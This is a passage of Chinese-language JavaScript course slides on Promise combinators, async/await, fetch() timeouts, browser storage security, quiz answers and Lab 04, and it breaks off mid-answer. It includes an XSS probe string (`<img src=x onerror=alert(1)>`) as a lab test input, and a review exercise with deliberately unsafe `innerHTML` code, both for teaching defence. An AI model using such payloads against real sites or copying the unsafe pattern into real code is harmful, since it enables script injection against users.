## 4.6 `Promise` 生命週期與現代組合器 (`all` / `allSettled` / `race`)

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### `Promise` 不可逆狀態機

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 460 144" width="100%" role="img" aria-label="Promise 狀態機示意圖：pending 單向不可逆轉為 fulfilled 或 rejected" style="max-height:146px;display:block;">
  <rect x="14" y="48" width="128" height="48" rx="9" fill="#fef3c7" stroke="#d97706" stroke-width="2"/>
  <text x="78" y="69" text-anchor="middle" font-size="13" font-weight="700" fill="#92400e">pending</text>
  <text x="78" y="86" text-anchor="middle" font-size="10.5" fill="#78350f">等待中（初始狀態）</text>

  <rect x="224" y="10" width="222" height="48" rx="9" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="335" y="31" text-anchor="middle" font-size="13" font-weight="700" fill="#134e4a">fulfilled (已兌現 value)</text>
  <text x="335" y="48" text-anchor="middle" font-size="10.5" fill="#0f766e">觸發 .then(onFulfilled) ➔ .finally()</text>

  <rect x="224" y="84" width="222" height="48" rx="9" fill="#fef2f2" stroke="#dc2626" stroke-width="2"/>
  <text x="335" y="105" text-anchor="middle" font-size="13" font-weight="700" fill="#991b1b">rejected (已拒絕 reason)</text>
  <text x="335" y="122" text-anchor="middle" font-size="10.5" fill="#b91c1c">觸發 .catch(onRejected) ➔ .finally()</text>

  <path d="M142 62 C178 62 184 34 220 34" stroke="#0d9488" stroke-width="2.2" fill="none"/>
  <polygon points="222,34 214,29 214,39" fill="#0d9488"/>
  <text x="180" y="34" text-anchor="middle" font-size="10.5" font-weight="700" fill="#0f766e">resolve</text>

  <path d="M142 82 C178 82 184 108 220 108" stroke="#dc2626" stroke-width="2.2" fill="none"/>
  <polygon points="222,108 214,103 214,113" fill="#dc2626"/>
  <text x="180" y="122" text-anchor="middle" font-size="10.5" font-weight="700" fill="#b91c1c">reject</text>
</svg>
</div>

- 狀態一旦落定 (**Settled**) 即永久不可改變；`.then()` 永遠回傳新 `Promise` 支援串聯。
- **ES2024 `Promise.withResolvers()`**：直接解構 `{ promise, resolve, reject }`，簡化事件轉 Promise 封裝。

</div>
<div class="card">

### 四大 `Promise` 並發組合器對照

| 組合器 | 完成條件 | 失敗行為與適用情境 |
| :--- | :--- | :--- |
| **`Promise.all(list)`** | **全部成功**回傳結果陣列 | 任一失敗即刻 reject (Fail-Fast)：強相依資料 |
| **`Promise.allSettled(list)`** | **等全部落定**（不論成敗） | 永不 reject，回傳 `{ status, value / reason }`：儀表板多卡片 |
| **`Promise.race(list)`** | **最快落定者**（不論成敗） | 競速逾時或最先回應勝出 |
| **`Promise.any(list)`** | **最快成功者** | 全部失敗才拋 `AggregateError`：多節點備援 |

```javascript
// 多卡片儀表板：單一 API 掛掉不應拖垮整頁！
const results = await Promise.allSettled([fetchTasks(), fetchTips()]);
```

</div>
</div>
<div class="callout">
💡 <strong>選型準則：</strong>需要全部資料缺一不可用 <code>Promise.all()</code>；各區塊可獨立顯示或部分降級時一律用 <code>Promise.allSettled()</code>。
</div>
</div>

<!--
Promise 是代表非同步運算最終結果的不可變狀態機：誕生時為 pending，一旦呼叫 resolve(value) 或 reject(reason) 轉為 fulfilled 或 rejected（統稱 settled），其狀態與結果即永久固定。ES6 至 ES2024 逐步完善了完整的並發組合器家族：Promise.all() 採 Fail-Fast 策略適合強相依請求；ES2020 的 Promise.allSettled() 等待全體任務結束並分別回報各筆成功或失敗狀態，最適合容錯式儀表板與批次匯入；Promise.race() 取最快落定者；ES2021 的 Promise.any() 則取最快成功者；ES2024 的 Promise.withResolvers() 則讓外部控制 resolve/reject 不再需要將邏輯包入建構子回呼內。
-->

---
<!-- header: '4.6 非同步、Event Loop、Fetch 與儲存' -->

## 4.6 `async` / `await` 實戰：避開意外瀑布流 (`Sequential` vs `Parallel`)

<div class="card-deck">
<div class="two-columns">
<div class="card">

### ⚠️ 常見效能陷阱：無相依卻循序 `await`

```javascript
// ❌ 循序瀑布流 (Waterfall)：兩支獨立 API 共耗時 300 + 400 = 700ms!
async function loadDashboardSlow() {
  const tasks = await fetchJson('/api/tasks'); // 等 300ms
  const stats = await fetchJson('/api/stats'); // 再等 400ms
  return { tasks, stats };
}

// ✅ 並行派發 (Parallel)：同時送出請求，總耗時 max(300, 400) = 400ms!
async function loadDashboardFast() {
  const [tasks, stats] = await Promise.all([
    fetchJson('/api/tasks'),
    fetchJson('/api/stats'),
  ]);
  return { tasks, stats };
}
```

</div>
<div class="card">

### `async` / `await` 核心規則與迴圈地雷

1. **`async` 函式永遠回傳 `Promise`**：即使 `return 42`，呼叫端收到的也是 `Promise.resolve(42)`。
2. **`await` 只暫停該函式內部**：不會阻塞外部主執行緒，`await` 之後的語句會以 **Microtask** 恢復執行。
3. **迴圈地雷：`Array.forEach(async ...)` 無效！**
   - `forEach` 不會等待 `async` 回呼的 Promise，導致外層函式提前結束。
   - **循序處理**請用 `for (const item of list) { await ... }`。
   - **並行處理**請用 `await Promise.all(list.map((x) => fetchItem(x)))`。

</div>
</div>
<div class="callout">
🚀 <strong>效能黃金律：</strong>僅在「後一請求需要前一請求的回傳值（如先取 <code>user.id</code> 再查訂單）」時才連續 <code>await</code>；彼此獨立的非同步作業一律透過 <code>Promise.all()</code> 或 <code>Promise.allSettled()</code> 並行執行！
</div>
</div>

<!--
ES2017 引入的 async / await 以同步程式碼的線性閱讀體驗包裝 Promise 鏈，並讓非同步例外能直接透過標準 try / catch / finally 區塊捕捉。然而新手最常犯兩類錯誤：第一是「意外的循序瀑布流 (Accidental Sequential Waterfall)」，對彼此無資料相依的多支 API 連續寫多行 await，導致總延遲變成各項延遲之和而非最大值；第二是在 Array.prototype.forEach() 中傳入 async 回呼並誤以為迴圈會自動等待完成。正確作法是明確區分相依關係：有相依性時使用 for...of 搭配 await，無相依性時以 list.map() 產生 Promise 陣列再交由 Promise.all() 並行等待。
-->

---
<!-- header: '4.6 非同步、Event Loop、Fetch 與儲存' -->

## 互動實驗室＋時序圖：<code>Promise</code> 並發組合器競速模擬

<div class="web-lab-stage" id="ch04-async-lab">
<div class="web-lab-toolbar">
  <button type="button" class="web-lab-btn is-active" data-async-mode="all">Promise.all()</button>
  <button type="button" class="web-lab-btn" data-async-mode="allSettled">Promise.allSettled()</button>
  <button type="button" class="web-lab-btn" data-async-mode="race">Promise.race()</button>
  <button type="button" class="web-lab-btn" data-async-mode="any">Promise.any()</button>
  <button type="button" class="web-lab-btn" id="async-fail-toggle">✅ API #2 模擬：正常 200 OK</button>
</div>
<div class="web-lab-grid-46">
<div class="web-lab-panel">
  <h3>⏱️ 循序瀑布流 vs 並行請求耗時圖</h3>
  <div class="web-svg-box" style="padding:6px;">
  <svg viewBox="0 0 420 152" width="100%" role="img" aria-label="Sequential vs Parallel Fetch Timeline" style="max-height:155px;display:block;">
    <text x="10" y="18" font-size="11.5" font-weight="700" fill="#991b1b">❌ Sequential await (~700ms 總和)：</text>
    <rect x="10" y="26" width="120" height="22" rx="4" fill="#fee2e2" stroke="#dc2626"/>
    <text x="70" y="41" text-anchor="middle" font-size="10.5" font-weight="700" fill="#991b1b">API #1 (300ms)</text>
    <rect x="134" y="26" width="160" height="22" rx="4" fill="#fecaca" stroke="#dc2626"/>
    <text x="214" y="41" text-anchor="middle" font-size="10.5" font-weight="700" fill="#7f1d1d">API #2 (400ms)</text>
    <rect x="298" y="26" width="110" height="22" rx="4" fill="#fef3c7" stroke="#d97706"/>
    <text x="353" y="41" text-anchor="middle" font-size="10.5" font-weight="700" fill="#92400e">API #3 (250ms)</text>
    <text x="10" y="78" font-size="11.5" font-weight="700" fill="#0f766e">✅ Parallel 同時派發 (僅取最大 400ms)：</text>
    <rect x="10" y="86" width="120" height="18" rx="4" fill="#ccfbf1" stroke="#0d9488"/>
    <text x="70" y="99" text-anchor="middle" font-size="10" font-weight="700" fill="#134e4a">API #1 · 300ms</text>
    <rect x="10" y="108" width="160" height="18" rx="4" fill="#99f6e4" stroke="#0f766e"/>
    <text x="90" y="121" text-anchor="middle" font-size="10" font-weight="700" fill="#134e4a">API #2 · 400ms</text>
    <rect x="10" y="130" width="100" height="18" rx="4" fill="#e0f2fe" stroke="#0284c7"/>
    <text x="60" y="143" text-anchor="middle" font-size="10" font-weight="700" fill="#0c4a6e">API #3 · 250ms</text>
    <line x1="170" y1="82" x2="170" y2="150" stroke="#0f766e" stroke-width="1.5" stroke-dasharray="3,2"/>
    <text x="178" y="120" font-size="11" font-weight="700" fill="#0f766e">400ms 完成!</text>
  </svg>
  </div>
</div>
<div class="web-lab-panel">
  <h3>組合器裁決模擬（點擊切換上方模式與故障注入）</h3>
  <div style="display:flex;gap:8px;flex-wrap:wrap;">
    <span class="web-lab-badge" id="async-status-badge">✅ Fulfilled (全部成功)</span>
    <span class="web-lab-badge is-warn" id="async-time-badge">總耗時：400ms</span>
  </div>
  <div class="web-lab-console" id="async-lab-console" style="min-height:112px;"></div>
  <div class="callout" id="async-lab-explain" style="font-size:13.5px;padding:7px 11px;margin-top:auto;"></div>
</div>
</div>
</div>

<!--
本頁結合效能時序圖與並發組合器互動模擬器，協助學習者精準區分四種 ECMAScript Promise 組合器在「全部成功」與「單一 API 失敗」情境下的行為差異。左側甘特時序圖對照了連續 await 導致延遲線性累加，以及同時啟動請求取最大值 max() 的效能差距。右側互動模擬器讓學生注入「API #2 (400ms) 發生 500 錯誤」故障：立即觀察出 Promise.all() 採 Fail-Fast 在 400ms 整批拒絕、Promise.allSettled() 完整保留第 1 與第 3 支成功結果，以及 Promise.race() 與 Promise.any() 因最快的 250ms 節點率先成功而照常完成回傳。
-->

---
<!-- header: '4.6 非同步、Event Loop、Fetch 與儲存' -->

## 4.6 現代 `fetch()` 工程規範：`res.ok`、`AbortSignal.timeout()` 與取消

<div class="card-deck">
<div class="two-columns-64">
<div class="card">

### 生產級非同步擷取範式（兩階段解析 + 逾時 + 取消）

```javascript
async function fetchTaskTip(url, userSignal) {
  // 複合取消：使用者主動取消 OR 5 秒逾時，先到者生效
  const signal = userSignal
    ? AbortSignal.any([userSignal, AbortSignal.timeout(5000)])
    : AbortSignal.timeout(5000);

  try {
    const res = await fetch(url, { signal });
    // ⚠️ fetch() 遇 HTTP 404/500 不會 reject，必檢 res.ok！
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    return await res.json(); // 第二步：非同步解析本文
  } catch (err) {
    if (err instanceof DOMException && err.name === 'TimeoutError') {
      throw new Error('遠端 API 請求逾時（5s）', { cause: err });
    }
    throw err;
  }
}
```

</div>
<div class="card">

### `fetch()` 四大必知工程守則

1. **兩步驟 `await`**：第一次 `await fetch()` 僅等到 HTTP 標頭抵達；第二次 `await res.json()` 才讀取完整回應本文。
2. **強制檢查 `if (!res.ok)`**：`fetch()` 僅在網路斷線、DNS 失敗、CORS 遭拒或被中止時才 reject；HTTP `404`/`500` 皆視為 resolved！
3. **`AbortSignal.timeout(5000)`**：逾時拋出 `DOMException` 且 `err.name === 'TimeoutError'`（區別於使用者手動取消的 `'AbortError'`）。
4. **送出 JSON 請求**：設定 `method: 'POST'`、`headers: { 'Content-Type': 'application/json' }` 與 `body: JSON.stringify(payload)`。

</div>
</div>
<div class="callout">
🛡️ <strong>防競態取消：</strong>快速切換分頁或重新搜尋時，透過 <code>AbortController</code> 取消前一次尚未回傳的舊 <code>fetch()</code>，徹底防止「慢到的舊回應覆蓋新畫面」！
</div>
</div>

<!--
Fetch API 是現代瀏覽器取代 XMLHttpRequest 的標準網路介面，但在生產環境中必須嚴格落實四項防禦措施。首先，fetch() 設計為兩階段非同步：連線並收到回應標頭即 resolve Response 物件，實際本文則需再呼叫 await res.json() 或 res.text() 消費串流。其次，HTTP 4xx/5xx 屬於伺服器正常回傳之協定回應，不會觸發 Promise rejection，未檢查 res.ok 會導致後續把錯誤 HTML 頁面送進 res.json() 而引發晦澀的 SyntaxError。第三，未設定逾時的請求在行動網路弱訊號下可能無限期懸掛，現代瀏覽器提供宣告式 AbortSignal.timeout(ms) 與複合取消 AbortSignal.any()，讓工程師以極簡語法同時處理超時與頁面切換取消。
-->

---
<!-- header: '4.6 非同步、Event Loop、Fetch 與儲存' -->

## 4.6 瀏覽器用戶端儲存比較與資安邊界

<div class="card-deck">
<div class="two-columns-64">
<div class="card">

### 四大用戶端儲存機制完整對照

| 儲存機制 | 容量上限 | 生命週期 | 請求自動夾帶 | 適用場景與特性 |
| :--- | :---: | :--- | :---: | :--- |
| **`localStorage`** | ~5 MB | 永久（同源共享） | 否 | 偏好設定、離線草稿（同步字串鍵值） |
| **`sessionStorage`** | ~5 MB | 關閉分頁即清除 | 否 | 單分頁表單暫存、精靈步驟狀態 |
| **Cookies** | ~4 KB | 可設 `Expires` / `Max-Age` | **是**（每次請求） | 認證 Session（搭配 **`HttpOnly; Secure; SameSite`**） |
| **`IndexedDB`** | 數百 MB+ | 永久（配額管理） | 否 | 非同步結構化物件、二進位 Blob、離線 PWA |

</div>
<div class="card">

### `localStorage` 防禦讀寫範式

```javascript
const KEY = 'web-lab04-sprint-v1';

function loadTasks(seed) {
  try {
    const raw = localStorage.getItem(KEY);
    if (!raw) return structuredClone(seed);
    const data = JSON.parse(raw);
    return Array.isArray(data) ? data : structuredClone(seed);
  } catch {
    // 防止受損 JSON、滿額或隱私權限阻擋導致白屏
    return structuredClone(seed);
  }
}
```

</div>
</div>
<div class="callout callout-warn">
🚨 <strong>重大資安警語：</strong><code>localStorage</code> 與 <code>sessionStorage</code> 可被同源任何 JavaScript（含遭 XSS 注入之惡意腳本或第三方套件）直接讀取！<strong>嚴禁將高權限認證 Token、密碼或個資任意存入 <code>localStorage</code></strong>，認證憑證應由後端以 <code>HttpOnly</code> + <code>Secure</code> + <code>SameSite</code> Cookie 管理。
</div>
</div>

<!--
現代瀏覽器提供四種定位迥異的用戶端儲存機制。Web Storage API（localStorage 與 sessionStorage）採同步阻塞式字串鍵值介面，適合存放數十 KB 以內的介面偏好或本地筆記，且讀寫務必包覆 try/catch 以防無痕模式停用儲存、QuotaExceededError 或受損 JSON 造成啟動崩潰。當需要儲存大型離線資料集或二進位檔案時，應選用非同步且支援索引查詢的 IndexedDB。從資訊安全角度審視，任何可由 JavaScript 讀取的儲存空間在遭遇 DOM XSS 時皆會瞬間失守，因此切勿將敏感憑證或長效 JWT 輕率存放在 localStorage 中，身份驗證工作階段應交由無法被 JS 存取的 HttpOnly Cookie 保護。
-->

---
<!-- header: '4.6 非同步、Event Loop、Fetch 與儲存' -->

## 概念核對問答 (CCQ 6)

<div class="ccq-columns">
<div class="ccq-text">

檢視下方非同步與 `fetch()` 程式碼（假設 `/api/404` 回傳 HTTP 404 Not Found，且請求在 50ms 後回應），下列關於輸出與行為的敘述何者<strong>正確</strong>？

```javascript
console.log('A');
setTimeout(() => console.log('B'), 0);
Promise.resolve().then(() => console.log('C'));
console.log('D');
// 另外執行：
fetch('/api/404')
  .then(() => console.log('OK'))
  .catch(() => console.log('ERR'));
```

- **A.** 前四行輸出 `A B C D`；後段 `fetch('/api/404')` 會進入 `.catch()` 印出 `'ERR'`。
- **B.** 前四行輸出 `A D B C`；後段 `fetch('/api/404')` 會進入 `.catch()` 印出 `'ERR'`。
- **C.** 前四行輸出 `A D C B`；後段 `fetch('/api/404')` 會自動拋出 `TimeoutError` 進入 `.catch()`。
- **D.** 前四行輸出 `A D C B`；後段 `fetch('/api/404')` 會進入 `.then()` 印出 `'OK'`，因 `fetch()` 不對 HTTP 404 reject。

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">⚡</div>
<strong>CCQ 6</strong><br>
Event Loop 順序<br>
<code>fetch()</code> 404 陷阱<br>
Microtask 優先權
</div>
</div>
</div>

<!--
本題同時檢驗 4.6 節兩大必考核心觀念：(1) Event Loop 排程規則為「同步 Call Stack 優先 ➔ 清空全部 Microtask ➔ 取出下一筆 Macrotask」，因此前四行先同步印出 A 與 D，接著排空 Promise.then 微任務印出 C，最後才執行 setTimeout(0) 宏任務印出 B，順序必為 A D C B；(2) Fetch API 只有在網路層失敗、DNS 錯誤、CORS 阻擋或中止訊號觸發時才會 reject，收到伺服器回傳的 HTTP 404 狀態碼仍屬成功通訊而 resolve Response 物件（其中 res.ok 為 false），因此未主動檢查 res.ok 時會進入 .then() 印出 'OK'。正確答案為 D。
-->

---
<!-- header: '4.7 綜合演練、Lab 04 與解答' -->

## 課堂程式碼審查挑戰 (Pair Code Review Challenge)

<div class="discussion-columns">
<div class="discussion-text">

請兩人一組，於 <strong>3 分鐘</strong>內找出下方舊式程式碼中的 <strong>4 個實務缺陷</strong>，並提出現代 ES6+ 重構方案：

```javascript
function renderAndLoad(tasks, listEl) {
  var sorted = tasks.sort((a, b) => b.priority - a.priority);
  listEl.innerHTML = '';
  for (var i = 0; i < sorted.length; i++) {
    listEl.innerHTML += `<li>${sorted[i].title}
      <button onclick="del(${i})">刪除</button></li>`;
  }
  fetch('/api/tip').then(r => r.json()).then(showTip);
}
```

1. **資料變異缺陷**：哪一行會偷偷破壞呼叫端傳入的 `tasks` 陣列？應改用何種 ES2023 方法？
2. **資安與效能缺陷**：迴圈內反覆 `listEl.innerHTML +=` 引發哪兩大問題？
3. **事件與維護缺陷**：行內 `onclick="del(${i})"` 有何隱憂？應改採何種 `O(1)` 架構？
4. **非同步容錯缺陷**：最後一行 `fetch()` 缺少哪三項關鍵防禦機制？

</div>
<div class="discussion-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">🔍</div>
<strong>Code Review</strong><br>
限時 3 分鐘<br>
找出 4 大缺陷<br>
提出現代重構解
</div>
</div>
</div>

<!--
本頁課堂思辨模擬真實軟體團隊的 Pull Request 程式碼審查，檢驗學生能否迅速辨識四類高風險反模式：(1) 使用 var 搭配就地變異的 tasks.sort() 破壞了外部陣列狀態，應改用 const sorted = tasks.toSorted(...)；(2) 迴圈中反覆執行 innerHTML += 不僅暴露 DOM XSS 弱點，還會於每次迭代重編整棵子樹造成 O(N 平方) 效能衰退與子節點監聽器流失，應改用 createElement / template + textContent + replaceChildren()；(3) 行內 onclick 違反嚴格 CSP 且依賴排序後索引值，應改為父容器事件委派加上 data-id 與 data-action；(4) fetch() 鏈結完全缺少 response.ok 檢核、AbortSignal.timeout() 逾時防禦與 try/catch 例外處理。
-->

---
<!-- header: '4.7 綜合演練、Lab 04 與解答' -->

## Lab 04 工程架構圖：不可變資料流 ➔ 安全 DOM ➔ 事件委派

<div class="card-deck">
<div class="web-svg-box" style="padding:12px 16px;">
<svg viewBox="0 0 920 265" width="100%" role="img" aria-label="Lab 04 Vanilla JS Architecture Diagram" style="max-height:265px;display:block;">
  <defs>
    <marker id="arr-j4" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
      <path d="M 0 1 L 10 5 L 0 9 z" fill="#0f766e"/>
    </marker>
  </defs>
  <rect x="16" y="24" width="188" height="106" rx="10" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="110" y="48" text-anchor="middle" font-size="14" font-weight="700" fill="#134e4a">1. State &amp; Storage</text>
  <text x="110" y="72" text-anchor="middle" font-size="11.5" fill="#334155">tasks[] + URLSearchParams</text>
  <text x="110" y="92" text-anchor="middle" font-size="11.5" fill="#0f766e">structuredClone() 快照</text>
  <text x="110" y="112" text-anchor="middle" font-size="11.5" fill="#475569">localStorage 容錯讀寫</text>

  <line x1="204" y1="77" x2="246" y2="77" stroke="#0f766e" stroke-width="2.2" marker-end="url(#arr-j4)"/>

  <rect x="250" y="24" width="194" height="106" rx="10" fill="#e0f2fe" stroke="#0284c7" stroke-width="2"/>
  <text x="347" y="48" text-anchor="middle" font-size="14" font-weight="700" fill="#0c4a6e">2. Pure Pipeline</text>
  <text x="347" y="72" text-anchor="middle" font-size="11.5" fill="#334155">.filter() ➔ .toSorted()</text>
  <text x="347" y="92" text-anchor="middle" font-size="11.5" fill="#0369a1">Object.groupBy() 統計</text>
  <text x="347" y="112" text-anchor="middle" font-size="11.5" fill="#475569">絕不變異原始 State</text>

  <line x1="444" y1="77" x2="486" y2="77" stroke="#0f766e" stroke-width="2.2" marker-end="url(#arr-j4)"/>

  <rect x="490" y="24" width="198" height="106" rx="10" fill="#fef3c7" stroke="#d97706" stroke-width="2"/>
  <text x="589" y="48" text-anchor="middle" font-size="14" font-weight="700" fill="#92400e">3. Safe DOM Render</text>
  <text x="589" y="72" text-anchor="middle" font-size="11.5" fill="#78350f">&lt;template&gt; + textContent</text>
  <text x="589" y="92" text-anchor="middle" font-size="11.5" fill="#b45309">replaceChildren() 批次掛載</text>
  <text x="589" y="112" text-anchor="middle" font-size="11.5" fill="#78350f">style.setProperty('--progress')</text>

  <line x1="688" y1="77" x2="726" y2="77" stroke="#0f766e" stroke-width="2.2" marker-end="url(#arr-j4)"/>

  <rect x="730" y="24" width="174" height="106" rx="10" fill="#f5f3ff" stroke="#7c3aed" stroke-width="2"/>
  <text x="817" y="48" text-anchor="middle" font-size="14" font-weight="700" fill="#5b21b6">4. Event Hub</text>
  <text x="817" y="72" text-anchor="middle" font-size="11.5" fill="#334155">O(1) 委派 + closest()</text>
  <text x="817" y="92" text-anchor="middle" font-size="11.5" fill="#6d28d9">Debounce 搜尋節流</text>
  <text x="817" y="112" text-anchor="middle" font-size="11.5" fill="#475569">&lt;dialog&gt; + CustomEvent</text>

  <path d="M817 130 L817 195 L110 195 L110 136" stroke="#7c3aed" stroke-width="2.2" stroke-dasharray="6,3" fill="none" marker-end="url(#arr-j4)"/>
  <rect x="295" y="176" width="330" height="36" rx="18" fill="#ffffff" stroke="#7c3aed" stroke-width="1.8"/>
  <text x="460" y="199" text-anchor="middle" font-size="12.5" font-weight="700" fill="#5b21b6">🔁 單向動作閉環：派發 Action ➔ 產生新 State ➔ 重繪</text>

  <rect x="16" y="226" width="888" height="30" rx="6" fill="#e2e8f0"/>
  <text x="460" y="246" text-anchor="middle" font-size="12" font-weight="700" fill="#1e293b">🌐 外部非同步匯入模組：fetch() + res.ok + AbortSignal.timeout(4000) + offline fallback</text>
</svg>
</div>
<div class="callout">
🏗️ <strong>架構全景：</strong>這張四步驟單向循環正是 <strong>React / Vue 3 現代前端框架的原生原型</strong>——學會 Ch04 單向資料流，Ch05 框架只是幫你自動化 Step 3！
</div>
</div>

<!--
這張系統架構圖將 Ch04 全章零散語法整合為單一高內聚前端工程循環：第一層管理不可變狀態與 localStorage/URL 持久化；第二層以純函式管線產出篩選與統計視圖；第三層透過 <template>、textContent 與 replaceChildren() 零 XSS 安全渲染；第四層以 O(1) 事件委派、Debounce 與原生 <dialog> 接收互動事件並回饋新狀態，形成穩固的單向資料流。這套原生架構直接為 Ch05 介紹框架的「宣告式 UI = f(State)」建立最強大的直覺橋樑。
-->

---
<!-- header: '4.7 綜合演練、Lab 04 與解答' -->

## Lab 04 實作預覽：Study Sprint Task & Snippet Tracker

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 實作專案與核心驗收模組

- 📖 **實習手冊**：[Lab 04 現代 JS 與安全 DOM 實戰](../../lab.html?file=LabDemo/u04_js/lab04_modern_js_dom.md)
- 🚀 **互動展示**：[Study Sprint Demo App](../../LabDemo/u04_js/demo/index.html)

| 模組 | 對應本章技術 |
| :--- | :--- |
| **不可變狀態** | `structuredClone()` Undo、`.toSorted()`、`.with()`、`Object.groupBy()` |
| **安全渲染** | `createElement` + `textContent` + `replaceChildren()`（零 XSS） |
| **互動與彈窗** | 父層 `#task-list` 事件委派、原生 `<dialog>`、`CustomEvent` |
| **非同步與儲存** | `fetch()` + `AbortSignal.timeout(4000)` + 離線降級 + `localStorage` |

</div>
<div class="card">

### 自我檢核攻防清單

1. **XSS 攻擊實測**：新增任務並輸入 `<img src=x onerror=alert(1)>`，確認畫面僅安全顯示純文字。
2. **網址篩選同步**：篩選主題與關鍵字後按重整鍵，確認透過 `URLSearchParams` 完整保留查詢條件。
3. **離線容錯實測**：於 DevTools ➔ Network 切換 **Offline**，點擊「載入遠端範例」，確認優雅降級且 Console 零未捕捉錯誤。
4. **開發環境提醒**：因採 `<script type="module">`，請使用本機伺服器（如 VS Code Live Server 擴充外掛）開啟展示。

</div>
</div>
<div class="callout">
🎯 <strong>延伸挑戰題：</strong>將單步 Undo 擴充為多層 Undo / Redo 堆疊，並以 <code>AbortSignal.any()</code> 實作「使用者手動取消 + 4 秒逾時」複合控制！
</div>
</div>

<!--
Lab 04 將第四章所有概念整合為一個零外部相依套件、可直接執行的原生 JavaScript 單頁應用程式 Study Sprint Task & Snippet Tracker。學生須在實作過程中逐項驗證 DOM XSS 防禦、不可變狀態與深拷貝還原、父容器事件委派、原生 dialog 模態框焦點與捲動隔離、CSS 變數驅動進度條，以及具備 AbortSignal.timeout() 逾時與離線降級機制的 fetch() 呼叫，為下一章導入現代前端框架奠定最扎實的底層平台能力。
-->

---
<!-- header: '4.7 綜合演練、Lab 04 與解答' -->

## AI 與 Antigravity 協作實務：建立 JS 程式碼品質審查技能

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 將本章規範封裝為專案 Skill

```markdown
<!-- .agents/skills/js-review/SKILL.md -->
# Modern JavaScript & Safe DOM Review Checklist

審查任何前端 .js 檔案時，強制檢查以下四大面向：
1. Immutability & Types:
   禁用 var 與 ==；排序改 .toSorted()；空值預設用 ??。
2. Zero-XSS DOM Safety:
   禁用未淨化 innerHTML/outerHTML；改 textContent + replaceChildren()。
3. Event Architecture & Performance:
   動態清單一律父層委派 + closest()；高頻 input/scroll 加 debounce/throttle；
   善用 AbortController signal 清理監聽器。
4. Resilient Async & Storage:
   每個 fetch() 必含 res.ok + AbortSignal.timeout() + try/catch；
   獨立請求改 Promise.all() 並行；禁存敏感 Token 於 localStorage。
```

</div>
<div class="card">

### 與 AI 協作的工程審查工作流

1. **規範先行 (Guardrails First)**：將團隊的 ES6+、XSS 防禦與非同步準則寫進 `.agents/skills/js-review/SKILL.md`，讓 AI 每次產出或審查程式碼自動遵循一致標準。
2. **要求可驗證測試案例**：請 AI 同步撰寫邊界測試（例如輸入 `<img src=x onerror=alert(1)>`、`retries: 0`、模擬 HTTP 404 與網路逾時）。
3. **人工把關關鍵決策**：工程師仍須親自審視資料流邊界、並行相依性與資安儲存政策，絕不盲目貼上未讀懂的程式碼。

</div>
</div>
<div class="callout">
🤖 <strong>AI 時代的核心競爭力：</strong>AI 能在數秒內生成 200 行 JavaScript，但唯有深刻理解 <strong>TDZ、閉包、DOM XSS、Event Loop 與 fetch 404 陷阱</strong>的工程師，才看得出來哪一行暗藏線上災難！
</div>
</div>

<!--
在 AI 輔助開發已成常態的軟體工程環境中，將課程學到的語言陷阱與資安準則轉化為可重複執行的專案技能檔 (.agents/skills/js-review/SKILL.md)，能系統化約束 AI 代理人的程式碼產出品質。透過明確列出四大自動化審查維度（不可變性與型別紀律、零 XSS DOM 操作、事件委派與節流清理、非同步逾時與儲存安全），開發團隊不僅能防止 AI 生成過時的 var、innerHTML 或漏檢 res.ok 的程式碼，也能將靜態審查融入日常 Pull Request 流程。
-->

---
<!-- header: '4.7 綜合演練、Lab 04 與解答' -->

## 參考解答與解析 (1/2：CCQ 1 – CCQ 3)

<div class="card-deck">
<div class="three-columns">
<div class="card">

### CCQ 1 正解：**C**

- **輸出**：`3 0 true false`
- `0 || 3` ➔ `3`（`||` 視 `0` 為 falsy）
- `0 ?? 3` ➔ `0`（`??` 僅對 `null`/`undefined` 生效）
- `typeof null === 'object'` ➔ `true`（1995 歷史相容特例）
- `(0 == false) && (0 === false)` ➔ `true && false` ➔ `false`

</div>
<div class="card">

### CCQ 2 正解：**B**

- **輸出**：`'UI:1' 'UI:2' undefined`
- `makeTracker('UI')` 建立私有閉包環境，保存 `prefix` 與 `hits` (`Map`)。
- 回傳物件僅暴露 `log` 函式，外部存取 `t.hits` 為 `undefined`（真正私有封裝）。
- 連續兩次 `t.log('btn')` 共用同一 `hits` 實例，計數器遞增為 `1` ➔ `2`。

</div>
<div class="card">

### CCQ 3 正解：**B**

- **輸出**：`1 2 true false '?tag=dom'`
- `toSorted()` 不變異原陣列 `a`（`a[0].id === 1`、`b[0].id === 2`），但屬淺複製，故 `a[0] === b[1]` 為 `true`。
- `structuredClone(a)` 深複製所有純物件，故 `a[0] === c[0]` 為 `false`。
- `searchParams.set('tag', 'dom')` 覆寫原鍵值。

</div>
</div>
<div class="callout">
📌 <strong>上半部核心複習：</strong>型別嚴謹（<code>===</code> / <code>??</code>）、閉包與現代集合（<code>Map</code> / <code>Set</code>）、不可變更新（<code>.toSorted()</code> / <code>structuredClone()</code>）構成可靠資料層基礎。
</div>
</div>

<!--
本頁統整第四章前半部三題隨堂概念核對問答 (CCQ 1 至 CCQ 3) 之完整解析。CCQ 1 聚焦 4.1 節邏輯或與空值合併的差異、typeof null 歷史特例與嚴格相等；CCQ 2 驗證 4.2 節閉包對外層詞彙環境的私有狀態保存與 Map 查表；CCQ 3 檢驗 4.3 節不可變陣列方法之淺層複製語意、structuredClone 深層隔離特性以及 URLSearchParams.set() 覆寫行為。教師可於課堂最後視學生作答分布針對錯誤率較高之觀念再做補強。
-->

---
<!-- header: '4.7 綜合演練、Lab 04 與解答' -->

## 參考解答與解析 (2/2：CCQ 4 – CCQ 6 與審查重構)

<div class="card-deck">
<div class="three-columns">
<div class="card">

### CCQ 4 正解：**C**

- `createElement('li')` + `textContent` 確保任何外部留言皆渲染為純 `#text` 節點，徹底阻斷 DOM XSS。
- `list.replaceChildren(...nodes)` 單次原子完成清空與批次插入，不觸發 HTML Parser 且無動態集合漏項問題。

</div>
<div class="card">

### CCQ 5 正解：**A**

